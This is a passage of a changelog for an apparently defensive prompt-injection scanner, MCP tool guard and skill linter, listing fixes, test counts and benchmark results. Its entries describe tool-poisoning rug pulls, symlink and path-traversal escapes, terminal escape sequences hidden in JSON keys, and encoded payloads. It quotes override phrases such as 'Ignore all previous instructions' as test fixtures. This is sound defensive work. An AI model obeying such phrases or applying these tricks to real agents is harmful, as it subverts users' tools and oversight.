  v2.8.8: pi_shield BLOCK 111 → 111, WARN 135 → 135, ALLOW 404 → 404, mean
  score 26.3615 → 26.3615; mcp_guard BLOCK 139 → 139, WARN 135 → 135,
  ALLOW 376 → 376, mean score 30.8692 → 30.8692. Noticed (BLOCK + WARN)
  remained 246 for pi_shield and 274 for mcp_guard; no recall decreased.
- CI matrix status: green on PR #19, run 47712923562 — Ubuntu 22.04 and
  Windows latest on Python 3.8, 3.10 and 3.12, plus the release gate.

## v2.8.7 — 2026-12-05

### Fixed — CRLF-safe tag/changelog gate

- The v2.8.6 tag run passed on Ubuntu but failed on Windows because the heading
  capture retained a trailing carriage return (`\r`) from CRLF checkouts. The
  failure was reproduced directly: the exact v2.8.6 heading passed as LF and
  failed as CRLF. Header extraction now stops at either CR or LF.
- The existing tag test now proves acceptance for both LF and CRLF text without
  adding a test method; **439 tests** remain the current count.
- The prompt benchmark covered all 8 hardened files with **zero defect false
  positives**, hardened mean **3.0**, vulnerable mean **46.3** across 13 files,
  and hardened/vulnerable separation **43.3**.
- No scanner or skill-linter production rule changed. The frozen 21-package
  evaluation and the prompt benchmark remain the fixed references for the
  re-run. The v2.8.6 tag stays in place and is never moved or deleted.

## v2.8.6 — 2026-12-05

### Fixed — nested metadata comments and wrapped sequence items

Two follow-up cases were reproduced on the published v2.8.5 before fixing:

1. **A comment hid an empty nested metadata value.** `author: # choose later`
   now fails exactly like an empty `author:` with one `SKILL-METADATA` finding.
   Valid nested values with ordinary comments, including quoted `#` characters,
   remain clean.
2. **A wrapped sequence item was mistaken for a completed multiline scalar.**
   The placement pass now tracks that a sequence has started, so indented
   continuation text belongs to the current item and a later item adds no
   `SKILL-FRONTMATTER-SYNTAX` finding. The unexpected-field verdict for `tags`
   stays unchanged.

### Verification and release hygiene

- Marked v2.8.5 as published on 2026-12-04 and added its measured results.
- 436 → 439 tests: two skill-linter regression methods and one tag/changelog
  gate. Existing CI runs on `v*` tags; the new test requires the latest
  CHANGELOG heading to match the exact tag and a release date, and exercises
  both acceptance and rejection locally and on pull requests.
- The frozen 21-package evaluation remains the reference for the re-run; the
  22 additional findings on issue samples remain unclassified.

## v2.8.5 — 2026-12-04

### Fixed — comment-aware scalar typing and multiline sequence placement

Two follow-up cases were reproduced on the published v2.8.4 before fixing:

1. **A comment after `allowed-tools:` hid an invalid sequence from type
   validation.** Scalar parsing now uses the same comment-free value as the
   placement check, so both block and indented sequences produce one
   `SKILL-FIELD-SCALAR` finding. An ordinary inline comment after a valid scalar
   remains clean.
2. **A top-level sequence after a multiline scalar was accepted as continuation
   text.** The placement pass now tracks non-comment scalar continuations, so
   the separate sequence produces one `SKILL-FRONTMATTER-SYNTAX` finding. A
   multiline scalar without that sequence and a field-owned sequence after a
   comment remain unchanged.

### Documentation and verification

- Marked v2.8.4 as published on 2026-12-04 and added its measured results.
- 434 → 436 tests after the comment-aware typing and multiline-placement
  regression methods.
- The external 21-package evaluation kept 17/17 exact rule-and-line matches
  with zero findings on clean or out-of-scope samples and 39 total findings.
- The prompt benchmark remained hardened 3.0, vulnerable 46.3, separation 43.3.
- The 22 additional findings on issue samples remain unclassified; they are
  not counted as either confirmed discoveries or false positives.

## v2.8.4 — 2026-12-04

### Fixed — YAML sequence placement and Arabic combining marks

Two follow-up cases were reproduced before fixing:

1. **Misplaced sequence items were silently ignored.** A top-level sequence
   before the first field, or after a scalar-valued field, now produces one
   `SKILL-FRONTMATTER-SYNTAX` finding. Sequences that genuinely belong to a
   field value stay quiet; `tags` still produces one unexpected-field finding,
   and an invalid `allowed-tools` sequence still produces one scalar error.
2. **Arabic combining marks were absent from prose path extraction.** Path
   tokens now accept combining diacritics, so `assets/مُذكّرات.txt` is checked
   in prose just as in Markdown. Missing files alert and present files stay
   clean.

### Documentation and verification

- Restored independent dated sections for v2.8.3 and v2.8.2, and documented
  ZIP extraction directory renaming in README.
- 432 → 434 tests after the YAML-placement and Arabic-diacritics regressions.
- The external 21-package evaluation kept 17/17 exact rule-and-line matches
  with zero findings on clean or out-of-scope samples and 39 total findings.
- The prompt benchmark remained hardened 3.0, vulnerable 46.3, separation 43.3.

## v2.8.3 — 2026-12-03

### Fixed — Unicode names, quieter YAML, and balanced Markdown paths

1. **Unicode skill names were rejected.** The name validator accepts Unicode
   lowercase alphanumerics with NFKC normalization, so a directory and skill
   named `ملاحظات` pass while uppercase letters, consecutive hyphens, and
   underscores remain rejected.
2. **Valid YAML sequences produced duplicate High findings.** Sequence items
   are continuation lines, so `tags` produces one `SKILL-FIELD-UNEXPECTED`
   finding instead of repeated syntax findings.
3. **Parentheses in a Markdown destination were treated as a missing file.**
   Plain destinations accept one balanced parenthesis level, so
   `assets/manual(v2).md` and its angle-bracket form resolve identically.

### Verification

432 tests passed. The external 21-package evaluation kept 17/17 exact
rule-and-line matches with zero findings on clean or out-of-scope samples, and
reduced duplicate findings from 66 to 39. The v2.8.1 tag was created against
2c45c5a before PR #10 merged and is superseded without moving or deleting it.

## v2.8.2 — 2026-12-03

### Fixed — maintenance review of the published v2.8.0

Four findings were reproduced on the v2.8.0 code before changing it:

1. **Existence probing could precede the package-boundary check.** Redirected
   components are now inspected with `lstat` before any full-path existence
   query, so outside-file existence cannot change the verdict.
2. **Unicode paths in prose were not extracted.** `config/إعدادات.txt` now
   reaches the same existence check as its Markdown-link form.
3. **An inline path containing spaces was split as if it were a command.**
   `assets/team notes.md` is checked as one path while command arguments remain
   excluded from the invoked script path.
4. **Ordinary YAML comments after `metadata:` were treated as invalid data.**
   Unquoted comments are stripped while quoted `#` characters and nested
   metadata checks stay intact.

### Verification

429 tests passed. The external 21-package evaluation kept 17/17 exact
rule-and-line matches with zero findings on clean or out-of-scope samples.

## v2.8.0 — 2026-12-03

### Added

- Optional `scripts/action_gate.py` for host-side tool authorization. The gate
  checks registered calls against application policy, obtains call-specific
  confirmation when required, and rechecks permission before execution.
- Offline Arabic and English MCP/RAG evaluation with a fixed 40-case corpus,
  per-source and per-language metrics, and JSON reports.
- MCP catalog refresh that verifies an existing pin store at startup and on
  list-change notifications. Catalog verification checks both the stored server
  and tool name before accepting a digest match.
- A dedicated `SKILL.md` linter and shared SARIF 2.1.0 export for the scanner and
  skill linter.
- Optional reviewed-document handling for exact-match MCP JSON documentation.
  Keeps the detection score and reports a warning while rendering the markup
  as text. The host supplies the approved digest for the tool session.
- GitHub Actions publishes the bilingual evaluation and skill SARIF reports
  as artifacts. The run summary includes case denominators, thresholds, and
  the dataset fingerprint for reproducible comparisons.
- Runnable offline MCP host example that combines catalog verification with
  per-call authorization and confirmation.

### Fixed — external skill-linter review: four reproduced failures

An external static review of the skill linter (21 frozen samples, findings
pinned before the scan) returned NO-GO with four reproducible failures.
Each was reproduced locally against the same samples before fixing, with
an attack and a clean regression case per fix:

1. **A package symlink escape in a prose path was invisible (SkillSlip
   P01).** `config/settings.txt -> /etc/hosts` scanned clean: the inline
   extractor only knew `./`, `../`, `scripts/`, `references/`, `assets/`
   prefixes, so the reference never reached the symlink check. Reference
   extraction now covers bare `dir/file` paths in inline code and in plain
   prose ("read config/settings.txt."), anchored to an existing top-level
   package entry so archive-member and runtime-artifact paths
   (`ppt/slides/slideN.xml`, `docProps/app.xml`) are not mistaken for
   package references.
2. **Six false positives in the official clean PPTX skill.** Command
   arguments were treated as part of the script path
   (`scripts/office/validate.py deck.pptx [--original src.pptx]` resolved
   as one missing file). Inline command invocations now check only the
   invoked script token, never its arguments.
3. **Unexpected frontmatter fields scanned clean (0/5).** Fields outside
   the Agent Skills specification (`hooks`, `domain`, `tags`, `version`,
   …) were silently skipped. New `SKILL-FIELD-UNEXPECTED` finding reports
   each one at its own line; `license` and `metadata` are recognized as
   specified fields.
4. **Flow-mapping `metadata` scanned clean (0/2).** New `SKILL-METADATA`
   finding enforces the specified flat string-to-string mapping: nested
   flow mappings such as `metadata: {"openclaw": {...}}` are rejected,
   while `{}` and flat block mappings stay clean.

Example-context false positives are resolved as part of the same change:
prose defaults (`` `./skills` ``), directory mentions (`` `scripts/` ``),
and attack strings (`` `../../tmp/.bashrc` ``) no longer raise
reference findings, while file-shaped traversal references
(`` `../../outside/secret.txt` ``) still do. Re-running the same samples
after the fix: flow mapping 2/2, unexpected fields 3/3 available samples,
P01 detected at line 5, PPTX skill fully clean, and no new findings on
any clean sample.

### Fixed — follow-up: valid flat flow metadata was rejected

A new probe after the four fixes found an over-correction in `_valid_metadata`:
`metadata: {author: example-org}` was rejected even though it is a flat
string-to-string mapping like its block-form equivalent. The parser now accepts
flat flow mappings with quoted punctuation and a trailing comma, while nested
mappings, sequences, malformed input, and empty values still produce
`SKILL-METADATA`. Added one attack-plus-clean regression method.

RELEASING step 5 now distinguishes natural-language `pi_scan` rules (Arabic
detection patterns required) from language-independent `skill_lint` protocol
rules (Arabic patterns not applicable; bilingual documentation still required).
The complete skill-linter rule set is now documented in `rule-inventory.md`,
`taxonomy-mapping.md`, and `defense-checklist.md` (#31), with live anchors. A
new documentation test prevents any future skill-linter rule from shipping
without those entries.

- 423 → 425 tests: one metadata regression method and one complete skill-rule
  documentation gate. The earlier 362 → 423 expansion included Markdown
  reporting, output-path validation, four MCP host integration cases, and the
  skill-linter review regressions.

## v2.7.3 — 2026-09-29

### Fixed — thirteenth-round review: two small anchors in pin validation

The twelfth round closed the packaging question (48 files, full zip
matches the patch-over-v2.7.0 tree, zero `.git` entries) and left two
small edits, both reproduced locally before fixing:

1. **A digest padded with a trailing newline measured 65 characters and
   passed.** The check used `match()` against a pattern ending in `$` —
   and `$` also matches before a final `\n`. The false digest then
   produced a spurious CHANGED alert and a store rewrite. Validation now
   uses `fullmatch`: exactly 64 lowercase hex characters, nothing more.
2. **A pin missing its `server` field loaded in the default scope.**
   `pin.get("server", "")` treats absence and the explicit empty string
   as the same thing; they are not. The field is now required — the
   explicit `""` (default-scope pins) stays legal, absence is refused.

Both refusals leave the store's bytes untouched; the six prior
validation cases and the valid-store round trip stay green.

### Benchmark and external corpus (method unchanged, VALIDATION.md)

Hardened 3.0 / vulnerable 46.3 / separation 43.3 — unchanged. garak
in-the-wild (650 prompts, SHA-256 c072aa09…): BLOCK 111 / WARN 135 /
ALLOW 404 — unchanged.

### Tests

4 new cases in `tests/test_fp_regression.py` (round 13: newline-padded
digest, trailing-garbage digest, and missing-server-field each refused
without a store rewrite, plus the default-scope round trip packaged per
the round's non-blocking note). 358 → 362 tests; 221 cases in the
regression file.

## v2.7.2 — 2026-09-28

### Fixed — twelfth-round review: the corruption-refusal contract completed, packaging restored

The eleventh round's three fixes (lock, CLI name escaping, null-entry
refusal) were all verified — including a real two-process lock-ordering
test — and it then completed the store-validation contract and caught a
packaging regression of ours:

1. **Malformed-entry validation is now total.** A pin holding only a
   well-formed digest was accepted: the missing-report logic depends on
   the absent `server` field (a pinned tool silently dropped off the
   missing list), and a later pin rewrote the file. A 64-character
   non-hex digest — including one opening with raw OSC bytes — was
   accepted too, and its stored bytes reached the terminal raw through
   the changed-report display. Every entry is now validated in full
   (64-char lowercase-hex digest, `name`/`server` types, ISO-8601
   `pinned_at`, key consistency with the server/name fields); the whole
   store is refused on any violation **without modifying a byte of it**,
   and the changed-report display escapes digests and timestamps like
   every other historical value.
2. **Packaging restored.** v2.7.1's full zip accidentally dropped
   `.github/workflows/tests.yml` and `.gitignore` — the archive
   exclusion pattern matched `.git*` broadly instead of the `.git/`
   directory only (46 files instead of 48). The exclusion is now
   surgical; the full zip and the patch-over-v2.7.0 produce the same
   project tree (minus git data).

### Benchmark and external corpus (method unchanged, VALIDATION.md)

Hardened 3.0 / vulnerable 46.3 / separation 43.3 — unchanged. garak
in-the-wild (650 prompts, SHA-256 c072aa09…): BLOCK 111 / WARN 135 /
ALLOW 404 — unchanged.

### Tests

6 new cases in `tests/test_fp_regression.py` (round 12: digest-only,
non-hex, control-char, key-inconsistent, and bad-timestamp entries each
refused without rewriting the store; valid-store round trip preserved).
352 → 358 tests; 217 cases in the regression file.

## v2.7.1 — 2026-09-28

### Fixed — eleventh-round review: three pin-store/CLI findings, one packaging fix

The tenth round verified the main pinning path (drift, invisible
characters, pin-survival semantics, 348 tests green, measurements
stable) and then, true to form, proved three ways the pin layer itself
could be subverted — each reproduced locally before fixing:

1. **Internally-corrupted stores were silently re-pinned.** A store
   entry like `"srv/fetch": null` read as "no pin", so the presented
   (possibly attacker-chosen) definition replaced it and the CLI exited
   with success — a silent reset of exactly the thing pinning exists to
   protect. `_load_pin_store` now validates every pin entry (must be an
   object with a 64-char digest string) and refuses the whole store with
   a clear error. Never an excuse to re-pin.
2. **Untrusted tool names reached the terminal raw through the new CLI.**
   A name carrying ESC/OSC 52, the C1 single-character OSC form, or ZWSP
   printed unescaped in the pinning report. Display output now routes
   every name (and the server label) through the categorical C-class
   escaper — the same rule as finding paths; raw values stay in the API.
3. **Concurrent pinning lost updates.** Two pin operations (two servers,
   two processes) both reported success but the last writer's snapshot
   won and the other pin vanished. Atomic rename alone serializes
   writes, not the read-modify-write that decides what to write: pinning
   now takes a cross-platform advisory lock (POSIX flock / Windows
   msvcrt.locking) on a sibling `.lock` file across the whole cycle; a
   concurrent test proves both servers' pins survive.

**Packaging**: the v2.7.0 full zip accidentally shipped the clone's
`.git` directory (23 objects). Distribution archives now exclude `.git`
— verified in this package.

**Research-precision note (reviewer's)**: the 36.5% MCPTox figure
measures tool-poisoning attack success against unpinned agents, not the
efficacy of pinning itself; the CHANGELOG/README now cite it strictly as
the threat-evidence base for adding pinning, which is what the paper
supports.

### Benchmark and external corpus (method unchanged, VALIDATION.md)

Hardened 3.0 / vulnerable 46.3 / separation 43.3 — unchanged. garak
in-the-wild (650 prompts, SHA-256 c072aa09…): BLOCK 111 / WARN 135 /
ALLOW 404 — unchanged.

### Tests

4 new cases in `tests/test_fp_regression.py` (round 11: null and
malformed pin entries refused, CLI name escaping for ESC/C1/ZWSP,
concurrent pins from two processes both surviving). 348 → 352 tests.

## v2.7.0 — 2026-09-28

### Added — tool-definition pinning against rug pulls (OWASP MCP03)

A rug pull is the quietest tool-poisoning variant: the server changes a
tool's description or schema *after* the user approved it. The tool name
stays trusted, the content turns hostile, and no single scan can see it
— yesterday's scan approved a different document than today's. The 2026
evidence converged on time-based controls (Microsoft's June 2026 MCP
guidance: signed manifests and metadata scanning; the MCPTox benchmark:
36.5% average attack success against unpinned tool poisoning), and this
was the strongest-evidenced open item since the v2.6.2 landscape note.

`mcp_guard.py` gains a pinning layer:

- `pin_tool_definitions(tools, store_path, server="")` — records a
  SHA-256 digest of every tool definition's canonical form (sorted keys,
  tight separators; unparseable strings hash as-is) at approval time.
- `verify_tool_pins(tools, store_path, server="")` — re-hashes the
  presented definitions on every (re)connection. Every entry in
  `changed` is a rug-pull alert with both digests and the pin's
  timestamp; `new` lists tools never pinned (needing a conscious
  decision); `missing` lists pinned tools the server no longer presents.
- Drift at pin time is *reported, never silently re-pinned* — the stored
  pin survives until a human re-pins after review.
- The store is a caller-owned JSON document, written atomically
  (temp-file + rename), versioned (`format`), and refuses to load if it
  is corrupted or foreign — no silent pin resets. Like SSH known_hosts
  it must live where connected servers cannot write it: pinning protects
  the channel against network content, not against a compromised
  operator seat (documented in the module and README).
- CLI: `python mcp_guard.py --pin-defs tools.json --store pins.json
  [--server NAME]` and `--verify-defs ...` — exit 0 clean, 2 new
  unpinned tools (or drift at pin time), 3 rug pull.

Any drift flags — including invisible-character edits, which change the
digest while the rendered text looks identical (`guard_tool_definition`
separately scans content for hostility).

### Benchmark and external corpus (method unchanged, VALIDATION.md)

Hardened 3.0 / vulnerable 46.3 / separation 43.3 — unchanged (the
scanner is untouched). garak in-the-wild (650 prompts, SHA-256
c072aa09…): BLOCK 111 / WARN 135 / ALLOW 404, noticed 37.8%, mean 26.4 —
unchanged (the shield is untouched).

### Tests

11 new cases in `tests/test_fp_regression.py` (round 10: pin/verify
cycle, description and schema drift, invisible-character drift,
canonical key ordering, new/missing reporting, server scoping, pin-time
drift not re-pinning, corrupted-store refusal, and the CLI cycle with
exit codes). 337 → 348 tests, all green on Python 3.8–3.12.

## v2.6.9 — 2026-09-24

### Fixed — CI matrix, take two: the digit guard is backported, so the tests are behavior-driven

v2.6.8 fixed the 3.12-only f-string in benchmark.py (verified on a real
3.11 interpreter) and version-gated the huge-integer tests on
`sys.version_info >= (3, 11)` — but the CI matrix stayed red on 3.8/3.10.
Reproducing on a real CPython 3.8.20 exposed the assumption error: the
integer-conversion digit guard is NOT a 3.11-only feature. It was
backported as the CVE-2020-10735 security fix (3.8.14+, 3.9.14+,
3.10.7+), and CI always runs the newest patch releases — so the guard
fires there and the note appears, which the version check declared
impossible. The tests no longer consult version numbers at all: they
assert the cross-runtime invariant (no crash, an allowed decision, no
false "size" claim) and inspect whatever note the runtime produced.
Verified green on CPython 3.8.20, 3.10.21, 3.11 and 3.12.

### Benchmark and external corpus (method unchanged, VALIDATION.md)

Hardened 3.0 / vulnerable 46.3 / separation 43.3 — unchanged. garak
in-the-wild (650 prompts, SHA-256 c072aa09…): BLOCK 111 / WARN 135 /
ALLOW 404 — unchanged.

### Tests

337 tests, all green on CPython 3.8.20, 3.10.21, 3.11 and 3.12 (two
existing cases made runtime-agnostic; no count change).

## v2.6.8 — 2026-09-24

### Fixed — CI matrix on Python 3.8/3.10: one legacy f-string form, two version-dependent tests

The v2.6.7 push was the first CI run to execute the test matrix on
Python 3.8 and 3.10 (all previous green runs pre-dated the rounds that
added these tests), and four jobs failed while 3.12 and the release
gate stayed green. Two distinct causes, both fixed and verified under a
real 3.11 interpreter:

1. **`benchmark.py` carried a Python 3.12-only f-string since it was
   written.** The surface-rule summary print concatenated two f-strings
   across lines *inside* the outer f-string's braces — a construct that
   only PEP 701 (3.12+) parses. Local runs on 3.12/3.14 and the gate
   job (pinned to 3.12) never noticed; the matrix only started parsing
   the file when the round-5 CR test began importing benchmark. The
   message now lives in a variable, parsed identically by 3.8+.
2. **Two huge-integer tests assumed Python 3.11+'s int-conversion
   guard.** The tests pinned the cross-version invariant (no crash,
   allowed decision, honest notes) and conditioned the note assertion
   on `sys.version_info >= (3, 11)` — *almost* right: the guard was
   backported as CVE-2020-10735 (3.8.14+/3.9.14+/3.10.7+), so CI's
   patch releases fired it anyway and the matrix stayed red. The
   follow-up that actually closed this is v2.6.9 below: the tests are
   behavior-driven, not version-gated.

Housekeeping the review rounds kept noting: the `\p` docstring escape
warning and two unclosed-file ResourceWarnings (benchmark.py, one test)
are gone. Full suite green on 3.11 and 3.12; 3.8/3.10 share 3.11's
f-string rules and the grammar check passes for every file.

### Benchmark and external corpus (method unchanged, VALIDATION.md)

Hardened 3.0 / vulnerable 46.3 / separation 43.3 — unchanged. garak
in-the-wild (650 prompts, SHA-256 c072aa09…): BLOCK 111 / WARN 135 /
ALLOW 404, noticed 37.8%, mean 26.4 — unchanged.

### Tests

337 tests, all green on Python 3.11 and 3.12 (two existing cases made
version-aware; no count change).

## v2.6.7 — 2026-09-24

### Fixed — ninth-round review: negation-vocabulary parity, two test hardenings, three log-wording corrections

The ninth round closed every item from the eighth (string roots, C1/ZWSP
display safety, the gate false-positive pairs, crash-proof CLI
assertions — each re-verified against the packaged bytes) and kept its
scope discipline: one functional regression, two test gaps, three
wording fixes. Done exactly so.

1. **Gate-negation vocabulary now covers the positive gate vocabulary.**
   v2.6.6's noun-bound negation check was narrower than the patterns it
   guards: "never ask for user **approval**", "never ask for **human**
   confirmation", and "لا تطلب **من المستخدم** تأكيد…" — all phrasings
   the positive rules accept — silently stopped firing PI-NO-CONFIRM-GATE
   (a regression against v2.6.5, which flagged them). Root cause: two
   linguistic lists maintained separately had drifted, as the eighth
   round predicted. The fix bridges negated verb → confirmation noun
   through the same function words the positive side allows ("for the
   human user", "من المستخدم"), with the noun stems unified
   (`confirm\w*`, `approv\w*`, consent, permission / تاكيد، موافقه، اذن،
   تصريح). The accumulated matrix — every case from rounds 5-9 plus
   these pairs, 21 in all — passes.
2. **C1/ZWSP CLI test hardened.** Each subprocess run now asserts the
   full success conditions (exit 1, report banner, decision line, no
   traceback); a crashed CLI can no longer pass on absent bytes.
3. **The "unicode-escaped" string-root fixture actually escapes now.**
   `json.dumps` leaves ASCII unescaped, so the previous sample would
   pass even on the regressed v2.6.5; the fixture builds real `\uNNNN`
   sequences and proves they decode to the intended text before
   asserting the block.
4. **Log wording corrected per the review.** The v2.6.6 entries no
   longer claim "all four acceptance criteria passed" (the honest
   statement: the specific fixes and measurements were confirmed; two
   regressions and a display gap remained then); "byte-for-byte" now
   applies only to hashes, with metrics described as "matched the
   published metrics"; and the escaping claim is scoped to how input
   characters render inside finding paths.

### Benchmark and external corpus (method unchanged, VALIDATION.md)

Hardened 3.0 / vulnerable 46.3 / separation 43.3 — unchanged. garak
in-the-wild (650 prompts, SHA-256 c072aa09…): BLOCK 111 / WARN 135 /
ALLOW 404, noticed 37.8%, mean 26.4 — unchanged for the sixth
consecutive measurement.

### Tests

6 new cases in `tests/test_fp_regression.py` (round 9: the three
negated/positive phrasing pairs EN+AR on top of the accumulated gate
matrix). 331 → 337 tests; 196 cases in the regression file. All green
on Linux; Windows matrix coverage per the round-6 tempfile fix and the
round-8/9 CLI assertions.

## v2.6.6 — 2026-09-24

### Fixed — eighth-round review: two regressions from v2.6.5's own fixes, and complete display escaping

The eighth round confirmed v2.6.5's specific fixes and matched the
published measurements (322 tests green on Windows), then caught two
regressions that v2.6.5's fixes introduced, plus a residual
display-safety gap. Its guidance was explicit: fix these specific
points, no scope expansion. Done, each with attack-side and benign-side
tests.

1. **JSON string roots are JSON again.** v2.6.5's shape check accepted
   only object/array roots, regressing a supported representation: a
   document that IS a string (`json.dumps("Ignore\\nall\\nprevious
   instructions")`) fell to the plain-text scan, which sees the escape
   spellings — ALLOW 0 where v2.6.4 blocked at 60. `"` is JSON-shaped
   again; a bare string document parses, decodes, and scans like any
   other. Notes now also tell syntax failures apart from resource
   failures: a malformed document gets no "limits" note (it was simply
   not JSON — the exception order matters, JSONDecodeError subclasses
   ValueError).
2. **Gate negation binds to the confirmation noun.** v2.6.5's
   span-level negation check fired on "Before sending, never ask
   irrelevant questions; get user confirmation" — a blanket span match
   killed a real gate ("get user confirmation") that happened to sit
   inside the same match span. The within-skip now requires the negated
   verb to carry the confirmation noun ("never ask for user
   confirmation" / "لا تطلب تأكيد…"), so an unrelated negated request
   beside a real gate leaves the gate standing, in English and Arabic.
   The stem form (`confirm\w*`) handles the before-branch's shortest-
   suffix span truncation. All ten historical gate cases re-verified.
3. **Display escaping is categorical.** v2.6.5 still let the C1 range
   (U+009D — the single-character OSC form) and invisible format
   characters (ZWSP, ZWJ, bidi marks) reach CLI stdout inside finding
   paths. The escaper now renders every input character whose Unicode
   class starts with C (control, format, surrogate, private-use,
   unassigned) as a visible escape inside finding paths; readable text
   passes through untouched. (Scoped honestly: this covers how input
   characters render in paths, not an audit of every byte a terminal
   can emit — the CLI's own color styling is intentional.)
4. **The CLI test can no longer pass on a crash.** It asserts the
   analysis report actually exists (banner + decision line), forbids a
   traceback in either stream, and a C1/ZWSP fixture joins the OSC 52
   regression case. The reviewer's editorial count is also corrected:
   test_fp_regression carries 190 methods (README/SKILL previously said
   179; the reviewer counted 181 — now verified directly).

### Benchmark and external corpus (method unchanged, VALIDATION.md)

Hardened 3.0 / vulnerable 46.3 / separation 43.3 — unchanged. garak
in-the-wild (650 prompts, SHA-256 c072aa09…): BLOCK 111 / WARN 135 /
ALLOW 404, noticed 37.8%, mean 26.4 — unchanged for the fifth
consecutive measurement.

### Tests

9 new cases in `tests/test_fp_regression.py` (round 8: JSON string
roots with benign counterparts, noun-bound gate negation EN+AR,
crash-proof CLI hygiene with C1/ZWSP fixtures). 322 → 331 tests;
190 cases in the regression file. All green on Linux; the matrix job on
Windows is exercised by the round-6 tempfile fix and the round-8 CLI
assertions.

## v2.6.5 — 2026-09-24

### Fixed — seventh-round archive review: four precision issues and one correction of our own claim

The seventh round verified the packaged v2.6.4 (304 tests green on
Windows, all measurements reproduced) and then did something harder than
finding new bugs: it disproved one of OUR claims. The v2.6.4 entry below
said the CLI terminal-sequence leak was "reviewed and not reproduced" —
that was wrong. Our round-6 test used INVALID JSON (a raw ESC byte inside
the document), which never reaches the path-embedding code; the
reviewer's fixture used `json.dumps`, producing VALID JSON whose parsed
key carries the OSC 52 sequence — and that key leaked a raw ESC into CLI
stdout through the VALUE's finding path. The discrepancy between the two
fixtures explained the disagreement; the finding stood. All four of the
round's items plus the corrected claim are fixed here, each with
attack-side and benign-side tests.

1. **Finding paths are display-safe everywhere.** v2.6.4 escaped the
   `$key[...]` preview but embedded the RAW key inside the VALUE's path
   (`$.<raw key>.<field>`). Every key embedding now passes through a
   control-character escaper; CLI stdout carries zero raw OSC sequences
   for the reviewer's exact fixture (decision BLOCK, exit 1).
2. **JSON shape checks run on the whitespace-stripped view.** A single
   leading space defeated both the depth guard and the escape unwrapping
   (JSON permits insignificant surrounding whitespace). The stripped view
   drives every shape decision; the original bytes are what gets scanned.
   `guard_tool_definition`'s re-serialization (`json.dumps` of a hostilely
   deep structure) is crash-proofed the same way. The fallback decoder
   now unescapes the FULL JSON escape set in a single left-to-right pass
   (no double-decoding: "\u005cn" stays backslash+n), so `\n`-escaped deep
   payloads are seen too. And the notes tell the truth: plain non-JSON
   text no longer wears the "exceeds parser limits" label (it was never
   JSON), and the label no longer claims a byte limit none enforces.
3. **Gate negation also checks the matched span.** "Before sending, never
   ask for user confirmation" / "قبل إرسال الرسائل لا تطلب تأكيد
   المستخدم" start matching at Before/قبل, so the negation sat INSIDE
   the match where no prefix check could see it — v2.6.4 treated both as
   gates (a regression v2.6.3 did not have). A span-level negation check
   now covers both languages, with positive counterparts in the tests.
4. **Markdown analysis view is line-ending neutral and label-normalized.**
   CRLF documents now reach the same verdict as their LF twins (a stray
   \r defeated the fence-closing match and swallowed the following
   image). Tilde fences accept any info string (verified against marked
   17.0.5 — "~~~about~text" IS a fence). Reference labels collapse
   internal whitespace per CommonMark ("two words" == "two  words").
   The docstring stops claiming the coverage is complete: the detector
   provides indicators; the renderer/network load policy stays the
   enforceable control.
5. **Decoded blobs cross the raw terminal-signal layer.** A base64/hex-
   wrapped OSC 8 hyperlink decoded into a normalized view where the
   escape no longer existed and scored 0; the decoded path now runs the
   raw-signal checks (tag block, OSC 52, conceal/hyperlink/REP/DCS) on
   the decoded bytes before the normalized surface.

### Benchmark and external corpus (method unchanged, VALIDATION.md)

Hardened 3.0 / vulnerable 46.3 / separation 43.3 — unchanged. garak
in-the-wild (650 prompts, SHA-256 c072aa09…): BLOCK 111 / WARN 135 /
ALLOW 404, noticed 37.8%, mean 26.4 — unchanged for the fourth
consecutive measurement.

### Tests

18 new cases in `tests/test_fp_regression.py` (round 7: display-safe
paths with the reviewer's valid-JSON fixture, JSON whitespace/escape
coverage, span-level gate negation EN+AR, CRLF/tilde/label markdown
cases, decoded raw signals). 304 → 322 tests, all green on Linux; the
round-6 tempfile fix targets the Windows matrix job.

## v2.6.4 — 2026-09-23

### Fixed — follow-up to the independent review of the packaged v2.6.3 zip

The sixth round reviewed the shipped archive itself (SHA-256 verified
against the published prefix) and confirmed v2.6.3's fixes and stable
measurements, then found one CI-blocking test defect, four partial fixes,
and two regressions from round 5's own changes. All were reproduced
locally before fixing; each ships with attack-side and benign-side tests.

1. **Windows CI breakage (release blocker).** The round-5 CR test
   hardcoded `/tmp/_fp_cr_test.txt` — FileNotFoundError on Windows, where
   the CI matrix runs it (279/280 there). Rewritten with
   `tempfile.TemporaryDirectory`, which also removes the fixed-name
   collision under parallel runs. The v2.6.3 entry's "all green on the CI
   matrix" claim is corrected: green on Linux; the Windows failure
   surfaced in independent review and is fixed here.
2. **Decoded payloads are normalized before scoring.** The v2.6.3 fix
   routed decoded blobs to the full pattern surface but skipped the
   normalization step that direct input crosses — a diacritized,
   fullwidth, or zero-width-wrapped payload decoded to raw bytes the
   patterns were never written for (BLOCK 60 direct, ALLOW 0 encoded).
   Decoded content now folds through NFKC + Arabic normalization first;
   equivalence tests pin direct == encoded for all three wrappers.
3. **JSON resource limits, completed.** A deterministic nesting-depth
   guard (400) replaces platform-recursion-luck: deep documents are never
   handed to `json.loads` at all. `ValueError` (a 5000-digit integer
   raises on Python 3.12+ via the int conversion guard) now fails over
   like any unparseable document, with an honest note. `guard_tool_definition`
   parses with the same posture. And a payload written with `\uNNNN`
   escapes inside an over-deep document is still seen: the fallback path
   scans an unescaped variant alongside the raw text (BLOCK 60 where the
   raw-text scan alone returned ALLOW 0).
4. **Gate negation is prefix-scoped.** The v2.6.3 window-based skip
   suppressed a REAL gate on the same line ("Do not ask irrelevant
   questions. Require user confirmation…") — a new false positive. The
   negation now suppresses only the verb it directly precedes (≤ 30 chars,
   match-anchored); `must not ask` and `لا تسأل` join the negation list;
   verdicts are stable across line wraps. Real gates with action-negation
   ("never send without asking") still count.
5. **Fenced-code stripping is CommonMark-correct, and reference images
   are complete.** Round 5's fence removal created a miss: "```bad`info"
   is NOT a fence (a backtick fence's info string may not contain a
   backtick — verified against marked 17.0.5), so the image under it is
   live and now flagged. Reference images cover the full/collapsed/
   shortcut forms and titled definitions.
6. **Concealment is one family at one weight on the same surface.**
   "Do not tell the user. Hide this from the user." stacked 40+35 in the
   base layer — the declared "family counts once" policy applied to the
   guard layer only. The three phrasings are now a single base pattern
   (40); the policy is documented as: same-surface duplicates collapse,
   independent evidence stacks (the env verb + bare-core pair is the
   deliberate example, covered by a design-invariant test).
7. **Quoted environment assignments.** `setx "PAGER" "C:\path"` and
   `set "PAGER=C:\path"` now score. Remaining dialect limits (value-side
   quoting variations, `read`, `env` prefixes) are documented in the
   pattern comment rather than silently unhandled.

**Reviewed and not reproduced:** the round-6 claim that CLI stdout leaks
